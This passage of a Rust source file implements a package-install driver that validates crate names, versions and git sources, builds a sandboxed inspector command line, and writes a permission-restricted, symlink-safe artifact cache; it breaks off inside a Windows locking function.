//! The `ipe rust add` / `ipe rust install` / `ipe rust remove` driver: source gating,
//! cache-artifact management, dynamic manifest lines, and sentinel DCE.
//!
//! Everything that touches an untrusted input is a parse-don't-validate
//! newtype ([`CrateName`], [`GitSource`]) — a value that exists has already
//! passed the gate, so no command-line or network step needs a defensive
//! re-check. There is NO shell anywhere: the inspector invocation is a
//! typed argv the caller hands to the `ipe_sandbox` jail — this crate
//! stays process-capability-free; the CLI composes [`inspector_argv`] +
//! `ipe_sandbox::run_in_bwrap_jail` + [`install_from_inspection`].
//!
//! The CLI owns the interactive trust confirmation; this module supplies
//! the gate, the summary text, and the file-level operations.

use std::collections::{BTreeMap, BTreeSet};
use std::ffi::OsString;
use std::path::{Path, PathBuf};

use crate::diag::{Diagnostic, SourceDefect};
use crate::naming::{WRAPPER_END_SENTINEL, WRAPPER_SENTINEL_PREFIX};
use crate::pkginfo::{CrateVersion, FeatureName, PackageName, PkgInfo};
use ipe_diagnostics::terminal::TerminalLine;

// ── crate-name gate ─────────────────────────────────────────────────────────

/// A validated crate name (`^[A-Za-z0-9_-]+$`, non-empty) — the only form
/// that can reach an inspector argv.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
pub struct CrateName(String);

impl CrateName {
    /// Validate and wrap a crate name.
    ///
    /// # Errors
    ///
    /// `IPE-F4411` when the name is empty or carries a character outside
    /// `[A-Za-z0-9_-]` (a shell metacharacter can never reach an argv).
    pub fn parse(s: &str) -> Result<Self, Diagnostic> {
        let legal = !s.is_empty()
            && s.chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-');
        if legal {
            Ok(Self(s.to_owned()))
        } else {
            Err(Diagnostic::SourceRejected {
                source: s.to_owned(),
                defect: SourceDefect::CrateNameIllegal,
            })
        }
    }

    /// The validated name.
    #[must_use]
    pub fn as_str(&self) -> &str {
        &self.0
    }
}

/// A validated crate version requirement.
///
/// The only form that can join a `name@version` inspector spec; the charset
/// mirrors the inspector's own semver gate (the value is spliced into a TOML
/// value position there).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct VersionPin(String);

impl VersionPin {
    /// Validate and wrap a version requirement (e.g. `0.49`, `=1.0.0-rc.6`).
    ///
    /// # Errors
    ///
    /// `IPE-F4411` when the requirement is empty or carries a character
    /// outside `[0-9A-Za-z.*=<>~^,+ -]`.
    pub fn parse(s: &str) -> Result<Self, Diagnostic> {
        let legal = !s.is_empty() && s.chars().all(crate::pkginfo::version_char_is_legal);
        if legal {
            Ok(Self(s.to_owned()))
        } else {
            Err(Diagnostic::SourceRejected {
                source: s.to_owned(),
                defect: SourceDefect::VersionReqIllegal { got: s.to_owned() },
            })
        }
    }

    /// The validated requirement text.
    #[must_use]
    pub fn as_str(&self) -> &str {
        &self.0
    }
}

/// A crate plus an optional version pin, as `ipe add <crate>[@<version>]`
/// accepts (mirrors `cargo add name@version`; a prerelease resolves only
/// through an exact pin).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CrateSpec {
    name: CrateName,
    version: Option<VersionPin>,
}

impl CrateSpec {
    /// Parse `name` or `name@version`; both halves go through their gates.
    ///
    /// # Errors
    ///
    /// `IPE-F4411` from whichever half fails its charset gate.
    pub fn parse(s: &str) -> Result<Self, Diagnostic> {
        match s.split_once('@') {
            Some((n, v)) => Ok(Self {
                name: CrateName::parse(n)?,
                version: Some(VersionPin::parse(v)?),
            }),
            None => Ok(Self {
                name: CrateName::parse(s)?,
                version: None,
            }),
        }
    }

    /// Build from already-validated halves (the `ipe rust install` manifest path).
    #[must_use]
    pub const fn new(name: CrateName, version: Option<VersionPin>) -> Self {
        Self { name, version }
    }

    /// The crate name.
    #[must_use]
    pub const fn name(&self) -> &CrateName {
        &self.name
    }

    /// The single positional inspector argument (`name` or `name@version`).
    #[must_use]
    pub fn inspector_arg(&self) -> String {
        self.version.as_ref().map_or_else(
            || self.name.as_str().to_owned(),
            |v| format!("{}@{}", self.name.as_str(), v.as_str()),
        )
    }
}

// ── git-source gate ─────────────────────────────────────────────────────────

/// The raw pin flags as the CLI collects them, before the gate.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct RawGitPin {
    /// `--rev` value, when given.
    pub rev: Option<String>,
    /// `--branch` value, when given.
    pub branch: Option<String>,
    /// `--tag` value, when given.
    pub tag: Option<String>,
}

/// A validated git revision pin — at most one of rev/branch/tag.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum GitPin {
    /// `--rev <commit>`.
    Rev(String),
    /// `--branch <name>`.
    Branch(String),
    /// `--tag <name>`.
    Tag(String),
    /// No pin — the repository default branch.
    Default,
}

/// The git hosts a source may name. Defaults to the public forges; the
/// caller extends or replaces it through [`HostAllowlist::from_override`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HostAllowlist(Vec<String>);

impl Default for HostAllowlist {
    fn default() -> Self {
        Self(vec![
            "github.com".to_owned(),
            "gitlab.com".to_owned(),
            "codeberg.org".to_owned(),
        ])
    }
}

impl HostAllowlist {
    /// Parse a comma-separated host list;
    /// empty/whitespace-only input keeps the default list.
    #[must_use]
    pub fn from_override(raw: &str) -> Self {
        let hosts: Vec<String> = raw
            .split(',')
            .map(str::trim)
            .filter(|h| !h.is_empty())
            .map(str::to_owned)
            .collect();
        if hosts.is_empty() {
            Self::default()
        } else {
            Self(hosts)
        }
    }

    /// The allowlisted hosts.
    #[must_use]
    pub fn hosts(&self) -> &[String] {
        &self.0
    }
}

/// A validated git source. A value of this type is, by existence, https,
/// host-charset-clean, host-allowlisted, and carries at most one pin.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GitSource {
    url: String,
    host: String,
    pin: GitPin,
}

impl GitSource {
    /// Run the full gate over a raw URL + raw pin flags.
    ///
    /// # Errors
    ///
    /// `IPE-F4411` naming the first broken rule; nothing has touched a
    /// command or the network when this returns.
    pub fn parse(
        raw_url: &str,
        pin: &RawGitPin,
        hosts: &HostAllowlist,
    ) -> Result<Self, Diagnostic> {
        let reject = |defect: SourceDefect| Diagnostic::SourceRejected {
            source: raw_url.to_owned(),
            defect,
        };
        let Some(rest) = raw_url.strip_prefix("https://") else {
            return Err(reject(SourceDefect::SchemeNotHttps));
        };
        let host = rest.split(['/', '?', '#']).next().unwrap_or("").to_owned();
        if host.is_empty() {
            return Err(reject(SourceDefect::HostMissing));
        }
        let host_clean = host
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'));
        if !host_clean {
            return Err(reject(SourceDefect::HostCharsetIllegal { host }));
        }
        if !hosts.0.iter().any(|h| h == &host) {
            return Err(reject(SourceDefect::HostNotAllowlisted {
                host,
                allowed: hosts.0.clone(),
            }));
        }
        if raw_url.chars().any(|c| c.is_whitespace() || c.is_control()) {
            return Err(reject(SourceDefect::HostCharsetIllegal { host }));
        }
        let present: Vec<&'static str> = [
            ("rev", pin.rev.is_some()),
            ("branch", pin.branch.is_some()),
            ("tag", pin.tag.is_some()),
        ]
        .into_iter()
        .filter_map(|(n, set)| set.then_some(n))
        .collect();
        if present.len() > 1 {
            return Err(reject(SourceDefect::MultiplePins { present }));
        }
        let gate_pin = |v: &str| -> Result<String, Diagnostic> {
            let legal = !v.is_empty()
                && !v.starts_with('-')
                && !v.chars().any(|c| c.is_whitespace() || c.is_control());
            if legal {
                Ok(v.to_owned())
            } else {
                Err(reject(SourceDefect::PinIllegal { got: v.to_owned() }))
            }
        };
        let pin = if let Some(r) = &pin.rev {
            GitPin::Rev(gate_pin(r)?)
        } else if let Some(b) = &pin.branch {
            GitPin::Branch(gate_pin(b)?)
        } else if let Some(t) = &pin.tag {
            GitPin::Tag(gate_pin(t)?)
        } else {
            GitPin::Default
        };
        Ok(Self {
            url: raw_url.to_owned(),
            host,
            pin,
        })
    }

    /// The validated URL.
    #[must_use]
    pub fn url(&self) -> &str {
        &self.url
    }

    /// The validated host.
    #[must_use]
    pub fn host(&self) -> &str {
        &self.host
    }

    /// The validated pin.
    #[must_use]
    pub const fn pin(&self) -> &GitPin {
        &self.pin
    }
}

// ── inspector invocation (typed argv, no shell) ─────────────────────────────

/// The inspector argv for one crate. Every element originates from a
/// validated newtype, so the argv is injection-free by construction; the
/// caller wraps it in the `ipe_sandbox` jail.
#[must_use]
pub fn inspector_argv(
    krate: &CrateSpec,
    features: &[String],
    git: Option<&GitSource>,
    allow_build_scripts: bool,
    fetch_only: bool,
) -> Vec<OsString> {
    let mut argv: Vec<OsString> = Vec::new();
    if fetch_only {
        argv.push("--fetch-only".into());
    }
    if allow_build_scripts {
        argv.push("--allow-build-scripts".into());
    }
    if !features.is_empty() {
        argv.push("--features".into());
        argv.push(features.join(",").into());
    }
    if let Some(g) = git {
        argv.push("--git".into());
        argv.push(g.url().into());
        match g.pin() {
            GitPin::Rev(r) => {
                argv.push("--rev".into());
                argv.push(r.into());
            }
            GitPin::Branch(b) => {
                argv.push("--branch".into());
                argv.push(b.into());
            }
            GitPin::Tag(t) => {
                argv.push("--tag".into());
                argv.push(t.into());
            }
            GitPin::Default => {}
        }
    }
    argv.push(krate.inspector_arg().into());
    argv
}

/// The trust-decision summary printed BEFORE any fetch: what will be
/// compiled, from where, and how much of it.
#[must_use]
pub fn trust_summary(
    krate: &CrateName,
    version: &str,
    git: Option<&GitSource>,
    transitive_count: usize,
) -> String {
    use std::fmt::Write;
    let mut out = format!(
        "About to fetch and COMPILE untrusted code:\n  crate:      {}\n",
        krate.as_str()
    );
    // Writing into a String is infallible.
    if !version.is_empty() {
        let _ = writeln!(out, "  version:    {version}");
    }
    if let Some(g) = git {
        let _ = writeln!(out, "  git source: {}", g.url());
    }
    let _ = write!(
        out,
        "  transitive dependencies to compile: {transitive_count}\n\
         Compiling runs the crate's build scripts and proc-macros (inside the\n\
         isolation jail). Continue?"
    );
    out
}

// ── project-local cache ─────────────────────────────────────────────────────

/// The module slug one installed crate is cached and emitted under.
///
/// Every value is a legal Rust module identifier that is no keyword, not the
/// lone `_`, and outside the reserved asserted-shim namespace
/// ([`crate::asserted::ASSERTED_SHIM_MODULE`]); it is also a fixed point of
/// the package-name folding. [`FfiSlug::of`] and [`FfiSlug::parse_canonical`]
/// are the only ways in.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub struct FfiSlug(String);

/// Why a spelling is refused as an [`FfiSlug`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SlugDefect {
    /// Empty, a byte outside `[a-z0-9_]`, or a leading digit.
    Charset,
    /// A Rust keyword, which no bare module identifier may be.
    Keyword,
    /// The lone `_`, which names no module.
    Underscore,
    /// Inside the reserved asserted-shim namespace `ipe_asserted`.
    Reserved,
    /// Not what any package name folds to.
    ///
    /// A trailing `_` follows only a stem that is a keyword or itself ends in `_`.
    NotCanonical,
}

impl std::fmt::Display for SlugDefect {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(match self {
            Self::Charset => {
                "a module slug must be non-empty, use only `a-z`, `0-9` and `_`, \
                 and not start with a digit"
            }
            Self::Keyword => "a module slug cannot be a Rust keyword",
            Self::Underscore => "a module slug cannot be the lone `_`",
            Self::Reserved => {
                "a module slug cannot begin with `ipe_asserted`, the namespace of the \
                 asserted-call shims"
            }
            Self::NotCanonical => "the module slug is not what any package name folds to",
        })
    }
}

impl FfiSlug {
    /// The slug a package name folds to.
    ///
    /// The name is lowercased and every byte outside `[a-z0-9]` becomes `_`;
    /// a leading digit gains a `_` prefix; a stem that is a Rust keyword
    /// ([`ipe_intern::is_rust_keyword`]) or already ends in `_` gains a `_`
    /// suffix. The reserved namespace is judged on both the lowercased and
    /// the folded spelling, so no folding step carries a name into it.
    ///
    /// # Errors
    ///
    /// [`SlugDefect::Reserved`] for a name in the asserted-shim namespace;
    /// [`SlugDefect::Underscore`] when the fold leaves the lone `_`.
    pub fn of(name: &PackageName) -> Result<Self, SlugDefect> {
        let lowered = name.as_str().to_ascii_lowercase();
        if is_reserved_slug(&lowered) {
            return Err(SlugDefect::Reserved);
        }
        let folded = fold_slug(&lowered);
        if folded == "_" {
            return Err(SlugDefect::Underscore);
        }
        if is_reserved_slug(&folded) {
            return Err(SlugDefect::Reserved);
        }
        Ok(Self(folded))
    }

    /// Parse a slug read back from a cache file name.
    ///
    /// Accepts exactly the spellings [`FfiSlug::of`] can produce:
    /// `^[a-z_][a-z0-9_]*$`, no keyword, not `_`, outside the reserved
    /// namespace, and a fixed point of the folding.
    ///
    /// # Errors
    ///
    /// The [`SlugDefect`] naming the first rule `raw` breaks.
    pub fn parse_canonical(raw: &str) -> Result<Self, SlugDefect> {
        let charset_ok = raw
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_');
        let leading_ok = raw
            .bytes()
            .next()
            .is_some_and(|b| b.is_ascii_lowercase() || b == b'_');
        if !(charset_ok && leading_ok) {
            return Err(SlugDefect::Charset);
        }
        if raw == "_" {
            return Err(SlugDefect::Underscore);
        }
        if ipe_intern::is_rust_keyword(raw) {
            return Err(SlugDefect::Keyword);
        }
        if is_reserved_slug(raw) {
            return Err(SlugDefect::Reserved);
        }
        let canonical = raw
            .strip_suffix('_')
            .is_none_or(|stem| ipe_intern::is_rust_keyword(stem) || stem.ends_with('_'));
        if !canonical {
            return Err(SlugDefect::NotCanonical);
        }
        Ok(Self(raw.to_owned()))
    }

    /// The slug text, a legal Rust module identifier.
    #[must_use]
    pub fn as_str(&self) -> &str {
        &self.0
    }
}

impl std::fmt::Display for FfiSlug {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

/// Fold an already-lowercased name to slug form (see [`FfiSlug::of`]).
fn fold_slug(lowered: &str) -> String {
    let mut out: String = lowered
        .chars()
        .map(|c| {
            if c.is_ascii_lowercase() || c.is_ascii_digit() {
                c
            } else {
                '_'
            }
        })
        .collect();
    if out.starts_with(|c: char| c.is_ascii_digit()) {
        out.insert(0, '_');
    }
    if ipe_intern::is_rust_keyword(&out) || out.ends_with('_') {
        out.push('_');
    }
    out
}

/// Whether `spelling` lies in the reserved asserted-shim namespace.
fn is_reserved_slug(spelling: &str) -> bool {
    spelling.starts_with(crate::asserted::ASSERTED_SHIM_MODULE)
}

/// The suffix that marks a cache entry as one installed crate's consumer manifest.
const CONSUMER_SUFFIX: &str = ".consumer.json";

/// The artifact file names for one bound crate, relative to the cache directory.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ArtifactNames {
    /// The `.ipei` type-environment seed.
    pub ipei: String,
    /// The `kernel.json` call registry.
    pub kernel_json: String,
    /// The `_bindings.rs` wrapper module.
    pub bindings: String,
    /// The `coverage.md` over-drop report.
    pub coverage: String,
    /// The injectable Ipê interface module.
    pub interface: String,
    /// The consumer manifest.
    pub consumer: String,
    /// The validated inspection document.
    pub pkg_json: String,
}

impl ArtifactNames {
    /// The artifact file names for `slug`.
    #[must_use]
    pub fn for_slug(slug: &FfiSlug) -> Self {
        Self {
            ipei: format!("{slug}.ipei"),
            kernel_json: format!("{slug}.kernel.json"),
            bindings: format!("{slug}_bindings.rs"),
            coverage: format!("{slug}.coverage.md"),
            interface: format!("{slug}.ipe"),
            consumer: format!("{slug}{CONSUMER_SUFFIX}"),
            pkg_json: format!("{slug}.pkg.json"),
        }
    }
}

/// The artifact paths for one bound crate.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ArtifactPaths {
    /// The `.ipei` type-environment seed.
    pub ipei: PathBuf,
    /// The `kernel.json` call registry.
    pub kernel_json: PathBuf,
    /// The `_bindings.rs` wrapper module.
    pub bindings: PathBuf,
    /// The `coverage.md` over-drop report.
    pub coverage: PathBuf,
    /// The injectable Ipê interface module (`<slug>.ipe`).
    pub interface: PathBuf,
    /// The consumer manifest (`<slug>.consumer.json`) — module/kernel names,
    /// opaque-type paths, pinned Cargo dep lines, and the included bindings.
    pub consumer: PathBuf,
    /// The validated inspection document (`<slug>.pkg.json`) — the raw
    /// inspector wire JSON that decoded through the [`PkgInfo`] gate. The
    /// TRUSTED source `load_catalog_from` re-derives `_bindings.rs` from: the
    /// stored `_bindings.rs` text is never trusted, only regenerated.
    pub pkg_json: PathBuf,
}

/// The per-project namespace directory ipe keeps its caches in.
pub const CACHE_NAMESPACE_DIR: &str = ".ipe";

/// The build-cache entry inside [`CACHE_NAMESPACE_DIR`].
pub const CACHE_SUBDIR: &str = "cache";

/// The FFI artifact cache directory, component by component, relative to its project root.
pub const FFI_CACHE_COMPONENTS: [&str; 4] = [CACHE_NAMESPACE_DIR, CACHE_SUBDIR, "ffi", "rust"];

/// The FFI artifact cache directory, relative to its project root, as text.
///
/// It is [`FFI_CACHE_COMPONENTS`] joined by `/`; the build fails if the two drift.
/// A path is always built from the components, never from this text: below a
/// Windows verbatim root `/` is no separator, so the text would name one entry.
pub const FFI_CACHE_REL: &str = ".ipe/cache/ffi/rust";

/// Permission bits of each FFI cache directory [`FfiCache::write_package`] creates on Unix: its owner's only.
///
/// The cache's bindings compile unsandboxed into the consumer crate, so no
/// other user may list, plant, or replace an entry in it.
pub const PRIVATE_DIR_MODE: u32 = 0o700;

/// Permission bits of each FFI cache artifact [`FfiCache::write_package`] writes on Unix: its owner's only.
pub const PRIVATE_FILE_MODE: u32 = 0o600;

/// The FFI cache directory, reached level by level beneath its project root, never through a link.
///
/// Every write and removal goes through it, so a link planted at a cache level
/// (a cloned repository can commit one) never redirects an artifact outside
/// the project; on Unix no later path lookup can be swapped either, since each
/// level is opened through the handle on the level above it.
struct CacheDir {
    /// The held handle on the cache directory.
    #[cfg(unix)]
    dir: std::fs::File,
    /// The cache directory, checked level by level without following a link.
    #[cfg(not(unix))]
    dir: PathBuf,
}

/// Why a cache level could not be reached: the level and the cause.
struct LevelError {
    path: PathBuf,
    source: std::io::Error,
}

/// The cache's exclusive install lock, released when dropped.
///
/// Every write and removal holds it from the occupant probe through its last
/// rename, so two installs racing on one slug run one after the other: the
/// second probe sees the first's record and refuses, never interleaving two
/// packages' artifacts under one slug.
struct InstallLock {
    /// The handle the advisory lock is held on.
    _held: std::fs::File,
}

/// The entry the non-Unix install lock is held on; no slug starts with `.`,
/// so it names no artifact.
#[cfg(not(unix))]
const INSTALL_LOCK_NAME: &str = ".install.lock";

/// `FILE_FLAG_OPEN_REPARSE_POINT`: open a link or junction itself, never its target.
#[cfg(windows)]
const FILE_FLAG_OPEN_REPARSE_POINT: u32 = 0x0020_0000;

/// `FILE_FLAG_BACKUP_SEMANTICS`: let an open name a directory, so it is judged, not failed.
#[cfg(windows)]
const FILE_FLAG_BACKUP_SEMANTICS: u32 = 0x0200_0000;

/// The longest an install waits for another holder of the cache's install lock.
///
/// A holder keeps the lock only across local artifact writes, so a wait this
/// long means a stopped or wedged holder; the install is refused, never hung.
const INSTALL_LOCK_WAIT: std::time::Duration = std::time::Duration::from_secs(60);

/// How often a waiting install retries the install lock.
const INSTALL_LOCK_POLL: std::time::Duration = std::time::Duration::from_millis(30);

/// Take `held`'s exclusive lock, retrying until `wait` has passed.
///
/// A lock still held elsewhere after `wait` is a `TimedOut` error.
fn lock_within(held: &std::fs::File, wait: std::time::Duration) -> std::io::Result<()> {
    let deadline = std::time::Instant::now().checked_add(wait);
    loop {
        match held.try_lock() {
            Ok(()) => return Ok(()),
            Err(std::fs::TryLockError::Error(e)) => return Err(e),
            Err(std::fs::TryLockError::WouldBlock) => {
                if deadline.is_none_or(|deadline| std::time::Instant::now() >= deadline) {
                    return Err(std::io::Error::new(
                        std::io::ErrorKind::TimedOut,
                        format!(
                            "another install held the cache's install lock for {} seconds; \
                             retry once it finishes",
                            wait.as_secs()
                        ),
                    ));
                }
                std::thread::sleep(INSTALL_LOCK_POLL);
            }
        }
    }
}

/// The name of a fresh temporary sibling of the entry `name`, unique to this call within this process.
fn temp_name(name: &str) -> String {
    use std::sync::atomic::{AtomicU64, Ordering};
    static NEXT_TEMP: AtomicU64 = AtomicU64::new(0);
    format!(
        "{name}.{}.{}.tmp",
        std::process::id(),
        NEXT_TEMP.fetch_add(1, Ordering::Relaxed)
    )
}

/// Create the directory at `project_root` and any absent parent, owner-only on Unix.
///
/// The root is the anchor its caller named, so it is reached as named; only the
/// cache levels beneath it are opened without following a link.
fn create_project_root(project_root: &Path) -> Result<(), LevelError> {
    let mut builder = std::fs::DirBuilder::new();
    builder.recursive(true);
    #[cfg(unix)]
    std::os::unix::fs::DirBuilderExt::mode(&mut builder, PRIVATE_DIR_MODE);
    builder.create(project_root).map_err(|source| LevelError {
        path: project_root.to_path_buf(),
        source,
    })
}

#[cfg(unix)]
impl CacheDir {
    /// Flags for opening one directory level.
    fn dir_flags() -> rustix::fs::OFlags {
        use rustix::fs::OFlags;
        OFlags::RDONLY | OFlags::DIRECTORY | OFlags::CLOEXEC
    }

    /// The cache beneath the directory at `project_root`; `None` when a level is absent and `create` is off.
    ///
    /// `project_root` itself is created (when `create`) and opened as named; each of
    /// [`FFI_CACHE_COMPONENTS`] is opened beneath its parent's handle without
    /// following a link, and created owner-only first when absent and `create`.
    /// A level that already exists keeps its mode; the loader's owner rule judges it.
    fn open(project_root: &Path, create: bool) -> Result<Option<Self>, LevelError> {
        use rustix::fs::{CWD, Mode, OFlags};
        use rustix::io::Errno;
        let fail = |path: &Path, e: Errno| LevelError {
            path: path.to_path_buf(),
            source: e.into(),
        };
        if create {
            create_project_root(project_root)?;
        }
        let mut level =
            match rustix::fs::openat(CWD, project_root, Self::dir_flags(), Mode::empty()) {
                Ok(fd) => std::fs::File::from(fd),
                Err(e) if e == Errno::NOENT && !create => return Ok(None),
                Err(e) => return Err(fail(project_root, e)),
            };
        let mut shown = project_root.to_path_buf();
        let flags = Self::dir_flags() | OFlags::NOFOLLOW;
        for name in FFI_CACHE_COMPONENTS {
            shown.push(name);
            match rustix::fs::openat(&level, name, flags, Mode::empty()) {
                Ok(fd) => {
                    level = std::fs::File::from(fd);
                    continue;
                }
                Err(e) if e == Errno::NOENT && create => {}
                Err(e) if e == Errno::NOENT => return Ok(None),
                Err(e) => return Err(fail(&shown, e)),
            }
            match rustix::fs::mkdirat(&level, name, Mode::RWXU) {
                Ok(()) => {}
                Err(e) if e == Errno::EXIST => {}
                Err(e) => return Err(fail(&shown, e)),
            }
            level = rustix::fs::openat(&level, name, flags, Mode::empty())
                .map(std::fs::File::from)
                .map_err(|e| fail(&shown, e))?;
        }
        Ok(Some(Self { dir: level }))
    }

    /// Take the cache's exclusive install lock, waiting at most `wait` while another holder has it.
    ///
    /// The lock is held on the cache directory's own handle, so no lock file
    /// is created in the cache.
    fn lock(&self, wait: std::time::Duration) -> std::io::Result<InstallLock> {
        // A fresh open of the directory, never a duplicate of the held handle:
        // the lock belongs to this guard alone and is released when it drops.
        let held = rustix::fs::openat(&self.dir, ".", Self::dir_flags(), rustix::fs::Mode::empty())
            .map(std::fs::File::from)?;
        lock_within(&held, wait)?;
        Ok(InstallLock { _held: held })
    }

    /// Write `contents` to a new owner-only temporary sibling of the entry `name`, returning the sibling's name.
    ///
    /// The sibling ([`temp_name`]) is created exclusively and never through a
    /// link, so [`CacheDir::commit`] later replaces the entry `name` itself: a
    /// link planted there is replaced, never written through, and an existing
    /// artifact never keeps a wider mode than [`PRIVATE_FILE_MODE`]. A failed
    /// write leaves no sibling.
    fn stage(&self, name: &str, contents: &str) -> std::io::Result<String> {
        use std::io::Write as _;

        use rustix::fs::{AtFlags, Mode, OFlags};
        use rustix::io::Errno;
        let temp = temp_name(name);
        let flags =
            OFlags::WRONLY | OFlags::CREATE | OFlags::EXCL | OFlags::NOFOLLOW | OFlags::CLOEXEC;
        let mode = Mode::RUSR | Mode::WUSR;
        let fd = match rustix::fs::openat(&self.dir, temp.as_str(), flags, mode) {
            Ok(fd) => fd,
            // Left by a dead process that ran under this pid: the name is this call's alone.
            Err(e) if e == Errno::EXIST => {
                rustix::fs::unlinkat(&self.dir, temp.as_str(), AtFlags::empty())?;
                rustix::fs::openat(&self.dir, temp.as_str(), flags, mode)?
            }
            Err(e) => return Err(e.into()),
        };
        match std::fs::File::from(fd).write_all(contents.as_bytes()) {
            Ok(()) => Ok(temp),
            Err(e) => {
                self.discard(&temp);
                Err(e)
            }
        }
    }

    /// Rename the staged sibling `temp` over the entry `name`; a failed rename removes the sibling.
    fn commit(&self, temp: &str, name: &str) -> std::io::Result<()> {
        let renamed = rustix::fs::renameat(&self.dir, temp, &self.dir, name).map_err(Into::into);
        if renamed.is_err() {
            self.discard(temp);
        }
        renamed
    }

    /// Remove the staged sibling `temp`, best effort.
    fn discard(&self, temp: &str) {
        let _ = rustix::fs::unlinkat(&self.dir, temp, rustix::fs::AtFlags::empty());
    }

    /// Keep the regular file at the entry `name` aside under a new temporary sibling, returning the sibling's name.
    ///
    /// The sibling is a second link to the same file, made without following
    /// a link at `name`, so the entry stays in place until a commit replaces
    /// it and [`PendingCacheChange`] can rename the sibling back. `None` when no
    /// regular file is there: a link or other entry is no artifact to restore.
    fn backup(&self, name: &str) -> std::io::Result<Option<String>> {
        use rustix::fs::{AtFlags, FileType};
        use rustix::io::Errno;
        match rustix::fs::statat(&self.dir, name, AtFlags::SYMLINK_NOFOLLOW) {
            Ok(entry) if FileType::from_raw_mode(entry.st_mode) == FileType::RegularFile => {}
            Ok(_) => return Ok(None),
            Err(e) if e == Errno::NOENT => return Ok(None),
            Err(e) => return Err(e.into()),
        }
        let kept = temp_name(name);
        let link =
            || rustix::fs::linkat(&self.dir, name, &self.dir, kept.as_str(), AtFlags::empty());
        match link() {
            Ok(()) => {}
            // Left by a dead process that ran under this pid: the name is this call's alone.
            Err(e) if e == Errno::EXIST => {
                rustix::fs::unlinkat(&self.dir, kept.as_str(), AtFlags::empty())?;
                link()?;
            }
            Err(e) => return Err(e.into()),
        }
        Ok(Some(kept))
    }

    /// Rename the kept sibling `kept` back over the entry `name`.
    fn restore(&self, kept: &str, name: &str) -> std::io::Result<()> {
        rustix::fs::renameat(&self.dir, kept, &self.dir, name).map_err(Into::into)
    }

    /// Refuse the entry `name` when it is a directory, which no rename can replace; any other entry, or none, passes.
    fn judge_replaceable(&self, name: &str) -> std::io::Result<()> {
        use rustix::fs::{AtFlags, FileType};
        use rustix::io::Errno;
        match rustix::fs::statat(&self.dir, name, AtFlags::SYMLINK_NOFOLLOW) {
            Ok(entry) if FileType::from_raw_mode(entry.st_mode) == FileType::Directory => {
                Err(std::io::ErrorKind::IsADirectory.into())
            }
            Ok(_) => Ok(()),
            Err(e) if e == Errno::NOENT => Ok(()),
            Err(e) => Err(e.into()),
        }
    }

    /// The text of the regular file `name`, read never through a link; `None` when no regular file is there.
    ///
    /// A link or other non-regular entry holds no record and reads as `None`,
    /// never followed, so the rename that replaces it is the next step; a
    /// directory, which no rename can replace, is an `IsADirectory` error, so
    /// the write is refused before any artifact changes. A text past
    /// [`OCCUPANT_PROBE_CAP`] bytes is an `InvalidData` error.
    fn read(&self, name: &str) -> std::io::Result<Option<String>> {
        use rustix::fs::{AtFlags, FileType, Mode, OFlags};
        use rustix::io::Errno;
        let flags = OFlags::RDONLY | OFlags::NOFOLLOW | OFlags::NONBLOCK | OFlags::CLOEXEC;
        let file = match rustix::fs::openat(&self.dir, name, flags, Mode::empty()) {
            Ok(fd) => std::fs::File::from(fd),
            Err(e) if e == Errno::NOENT => return Ok(None),
            Err(e) => {
                let entry = rustix::fs::statat(&self.dir, name, AtFlags::SYMLINK_NOFOLLOW)?;
                return match FileType::from_raw_mode(entry.st_mode) {
                    FileType::RegularFile => Err(e.into()),
                    FileType::Directory => Err(std::io::ErrorKind::IsADirectory.into()),
                    FileType::Symlink
                    | FileType::Fifo
                    | FileType::Socket
                    | FileType::CharacterDevice
                    | FileType::BlockDevice
                    | FileType::Unknown => Ok(None),
                };
            }
        };
        let kind = file.metadata()?.file_type();
        if kind.is_dir() {
            return Err(std::io::ErrorKind::IsADirectory.into());
        }
        if !kind.is_file() {
            return Ok(None);
        }
        read_capped(file).map(Some)
    }

    /// Remove the entry `name`, never through a link; an absent entry is fine.
    fn remove(&self, name: &str) -> std::io::Result<()> {
        use rustix::io::Errno;
        match rustix::fs::unlinkat(&self.dir, name, rustix::fs::AtFlags::empty()) {
            Ok(()) => Ok(()),
            Err(e) if e == Errno::NOENT => Ok(()),
            Err(e) => Err(e.into()),
        }
    }
}

#[cfg(not(unix))]
impl CacheDir {
    /// The cache beneath `project_root`; `None` when a level is absent and `create` is off.
    ///
    /// Each level is inspected without following a link, and created first
    /// when absent and `create`; a link (a Windows junction included) or a
    /// level that is not a directory is refused.
    fn open(project_root: &Path, create: bool) -> Result<Option<Self>, LevelError> {
        use std::io::ErrorKind;
        if create {
            create_project_root(project_root)?;
        }
        let mut level = project_root.to_path_buf();
        for name in FFI_CACHE_COMPONENTS {
            level.push(name);
            let fail = |source: std::io::Error| LevelError {
                path: level.clone(),
                source,
            };
            match std::fs::symlink_metadata(&level) {
                Ok(_) => {}
                Err(e) if e.kind() == ErrorKind::NotFound && create => {
                    match std::fs::create_dir(&level) {
                        Ok(()) => {}
                        Err(e) if e.kind() == ErrorKind::AlreadyExists => {}
                        Err(e) => return Err(fail(e)),
                    }
                }
                Err(e) if e.kind() == ErrorKind::NotFound => return Ok(None),
                Err(e) => return Err(fail(e)),
            }
            let meta = std::fs::symlink_metadata(&level).map_err(fail)?;
            if !meta.file_type().is_dir() {
                return Err(fail(ErrorKind::NotADirectory.into()));
            }
        }
        Ok(Some(Self { dir: level }))
    }

    /// Take the cache's exclusive install lock, waiting at most `wait` while another holder has it.
    ///
    /// The lock is held on [`INSTALL_LOCK_NAME`], opened as the entry itself,
    /// never through a link.
    fn lock(&self, wait: std::time::Duration) -> std::io::Result<InstallLock> {
